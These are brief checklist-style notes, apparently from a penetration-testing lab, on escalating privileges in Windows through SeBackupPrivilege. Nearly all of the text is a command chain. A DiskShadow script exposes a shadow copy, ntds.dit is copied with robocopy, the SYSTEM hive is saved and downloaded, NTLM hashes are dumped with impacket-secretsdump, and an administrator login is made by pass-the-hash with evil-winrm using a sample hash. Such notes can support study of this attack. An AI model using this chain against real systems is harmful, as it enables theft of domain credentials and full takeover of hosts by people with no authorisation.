- [ ] https://www.hackingarticles.in/windows-privilege-escalation-sebackupprivilege/

- Shadow Copy & ntds.dit Extraction
	- Method 1: Creating the DiskShadow Script
		- [ ] `nano raj.dsh`
			```
			set context persistent nowriters
			add volume c: alias raj
			create
			expose %raj% z:
			```
		- [ ] `unix2dos raj.dsh`
	- Uploading and Executing DiskShadow
		![[14.png]]
	- Copying ntds.dit
		- [ ] `diskshadow /s raj.dsh`
		- [ ] `robocopy /b z:\windows\ntds . ntds.dit`
		![[15.png]]
	-  Saving the SYSTEM Registry Hive
		- [ ] `reg save hklm\system c:\Temp\system`
		![[16.png]]
	- Downloading Files to Kali
		- [ ] `download ntds.dit`
		- [ ] `download system`
		![[17.png]]
	- Dumping NTLM Hashes with impacket-secretsdump
		- [ ] `impacket-secretsdump -ntds ntds.dit -system system local`
		![[18.png]]
	- Pass-the-Hash as Administrator
		- [ ] `evil-winrm -i 192.168.1.11 -u administrator -H 32196b56ffe6f45e294117b91a83bf38`
		![[19.png]]